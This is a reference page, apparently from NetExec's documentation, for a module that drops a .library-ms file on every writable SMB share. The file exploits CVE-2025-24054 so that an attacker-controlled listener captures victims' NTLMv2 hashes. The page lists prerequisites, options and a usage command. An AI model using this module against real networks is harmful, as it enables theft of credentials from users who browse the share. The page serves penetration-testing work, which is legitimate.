# `drop-library-ms`

> Creates and uploads an arbitrary .library-ms on writable shares, leveraging CVE-2025-24054 for looting NTLMv2 hash

<p class="nxc-badges"><span class="nxc-badge nb-cred">Any cred</span> <span class="nxc-badge nb-ph-privilege-escalation">Privesc</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">smb</span></p>

| | |
|---|---|
| **Access tier** | You have a valid credential (domain or local, non-admin) |
| **Phase** | :material-arrow-up-bold-box: Privilege escalation / abuse |
| **Protocols** | `smb` |
| **Requires** | `share-write` |
| **Produces** | <span class="nxc-badge nb-prod-hot">NTLM capture</span> |

!!! warning "Extra prerequisite"

    On top of the access tier above, this needs **write access to a share**.

!!! tip "When to use it"

    Leaves a .library-ms file whose icon points to your listener, capturing NTLMv2 when a victim interacts with the share.

!!! danger "Opsec — loud"

    Writes a file to every writable share; exploits CVE-2025-24054; triggers when a user opens/browses the share.

??? note "Module options (`-o KEY=value`)"

    | Option | Description |
    |---|---|
    | `SERVER` | Attacker machine |
    | `NAME` | File name |
    | `IGNORE` | Specific shares to ignore (comma separated, default: C$,ADMIN$,NETLOGON,SYSVOL) |
    | `CLEANUP` | Cleaning option (True or False) |

## Usage

```bash
nxc smb <target> -u <user> -p <pass> -M drop-library-ms -o SERVER=<value>
```

Options: `SERVER`, `NAME`, `IGNORE`, `CLEANUP` — pass with `-o KEY=value`.

## See also

[`smb` protocol](../protocols/smb.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/drop-library-ms.py` (91 lines)</small>
